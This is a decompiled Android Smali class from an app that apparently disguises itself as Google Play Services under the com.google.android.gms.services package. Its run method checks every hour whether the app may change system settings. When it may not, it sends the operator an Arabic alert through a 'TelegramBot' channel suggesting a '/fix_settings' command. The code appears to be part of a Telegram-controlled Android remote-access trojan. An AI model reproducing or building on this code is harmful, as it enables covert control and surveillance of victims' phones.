.class Lcom/google/android/gms/services/Features$49;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->checkWriteSettingsPeriodically()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 7309
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 2

    .prologue
    .line 7313
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 7314
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-static {v0}, Landroid/provider/Settings$System;->canWrite(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 7315
    const-string v0, "\u26a0\ufe0f *[ \u062a\u0646\u0628\u064a\u0647 ]* \u0635\u0644\u0627\u062d\u064a\u0629 \u062a\u0639\u062f\u064a\u0644 \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a \u063a\u064a\u0631 \u0645\u0641\u0639\u0644\u0629\n\u2699\ufe0f \u0627\u0633\u062a\u062e\u062f\u0645 \u0623\u0645\u0631 /fix_settings \u0644\u062a\u0641\u0639\u064a\u0644\u0647\u0627"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 7318
    :cond_0
    const-wide/32 v0, 0x36ee80

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 7320
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method
